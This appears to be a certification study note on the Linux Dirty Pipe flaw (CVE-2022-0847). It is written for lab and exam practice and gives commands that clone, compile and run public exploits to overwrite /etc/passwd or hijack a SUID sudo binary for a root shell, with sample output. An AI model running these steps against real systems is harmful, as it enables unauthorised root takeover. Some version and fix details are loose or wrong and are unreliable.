---
tags:
  - cpts
  - penetration-testing
  - dirty-pipe-cve-2022-0847

date: "2023-10-15"
status: complete
difficulty: advanced
---

# Dirty Pipe (CVE-2022-0847)

> **🎯 Objective:** Understand and exploit the Dirty Pipe vulnerability in Linux kernels.

---

## 📋 Overview

Dirty Pipe is a kernel-level vulnerability that allows unauthorized writing to root-owned files through pipe mechanism exploitation. This vulnerability affects Linux kernels from 5.8 to 5.17, similar to but distinct from the Dirty Cow (CVE-2016-5195) vulnerability.

**Key Concepts:**
- Kernel Pipe Mechanism
- Exploitation of Vulnerable Kernels
- Privilege Escalation via File Manipulation

---

## 🔍 Phase 1: Discovery & Enumeration

### Initial Reconnaissance
```bash
uname -r
```

### Service-Specific Enumeration
N/A

### High-Value Targets to Search For

| File/Artifact | Why It Matters |
|---|---|
| `etc/passwd` | Contains user information, including root password |
| `/usr/bin/sudo` | SUID binary that can be hijacked for privilege escalation |

> [!TIP] Keyword Search Strategy
> Always grep for these keywords in downloaded files:
> ```text
> password | passwd | pwd | secret | token | key | credential
> conn | connect | auth | login | admin | root | backup
> ```

---

## 💥 Phase 2: Vulnerability Identification

### Common Findings Matrix

| Finding | Impact | Severity |
|---|---|---|
| Kernel version within vulnerable range (5.8-5.17) | Immediate privilege escalation possible | High |

### Misconfiguration Checklist
- [ ] Kernel version is in the affected range (5.8 to 5.17)
- [ ] SUID binaries are present and exploitable

---

## ⚔️ Phase 3: Exploitation

### Attack Vector 1: /etc/passwd Modification
```bash
# Download Dirty Pipe exploits
git clone https://github.com/AlexisAhmed/CVE-2022-0847-DirtyPipe-Exploits.git
cd CVE-2022-0847-DirtyPipe-Exploits

# Compile and execute exploit-1
bash compile.sh
./exploit-1

# Output:
# Backing up /etc/passwd to /tmp/passwd.bak ...
# Setting root password to "piped"...
# Password: [enter "piped"]
# Restoring /etc/passwd from /tmp/passwd.bak...
# Done! Popping shell...

# Root shell obtained
id
```

### Attack Vector 2: SUID Binary Hijacking
```bash
# Find SUID binaries
find / -perm -4000 2>/dev/null | head -10

# Execute exploit-2 with SUID binary path
./exploit-2 /usr/bin/sudo

# Output:
# [+] hijacking suid binary..
# [+] dropping suid shell..
# [+] restoring suid binary..
# [+] popping root shell.. (dont forget to clean up /tmp/sh ;))

# Root shell obtained
id
```

### Attack Vector 3: Manual File Modification
```bash
# Basic concept - write to read-only files
# Requires understanding of pipe mechanics
# Advanced exploitation technique
gcc -o dirtypipe exploit.c
./dirtypipe
```

---

## 🧠 Phase 4: Post-Exploitation

### Privilege Escalation Paths
```bash
id
cat /root/flag.txt
```

### Persistence & Lateral Movement
N/A

---

## 🗺️ Exam Mental Model

```text
Dirty Pipe (CVE-2022-0847)
├── Kernel Version Check
│   ├── uname -r
│   └── Vulnerable Range: 5.8.x - 5.17.x
├── Exploitation Techniques
│   ├── /etc/passwd Modification
│   │   ├── Compile and Execute exploit-1
│   │   └── Set root password to "piped"
│   └── SUID Binary Hijacking
│       ├── Find SUID binaries
│       └── Execute exploit-2 with SUID binary path
└── Post-Exploitation
    ├── Privilege Escalation Paths
    │   └── id, cat /root/flag.txt
```

> [!SUCCESS] Dirty Pipe Rule of Thumb
> Always check the kernel version before attempting to exploit.

---

## 🛡️ Defensive Perspective

| Attack | Detection | Mitigation |
|---|---|---|
| Exploitation via Dirty Pipe | Kernel module monitoring, file integrity checks | Update to a patched kernel (5.18 or later) |

---

## 📚 Key Takeaways

> [!ABSTRACT] Must Remember
> 1. Check the kernel version using `uname -r` before attempting exploitation.
> 2. Exploitation techniques include modifying `/etc/passwd` and hijacking SUID binaries.
> 3. Post-exploitation involves privilege escalation paths like reading flags.

---

## 🔗 Related Topics

- [[Dirty Cow (CVE-2016-5195)]]
- [[Kernel-Level Vulnerabilities]]
- [[Privilege Escalation Techniques]]

---

## 🧪 Practice

- [ ] HTB Room: Dirty Pipe
- [ ] CTF Challenge: Exploit Dirty Pipe in a simulated environment
- [ ] Reproduce exploit manually without tools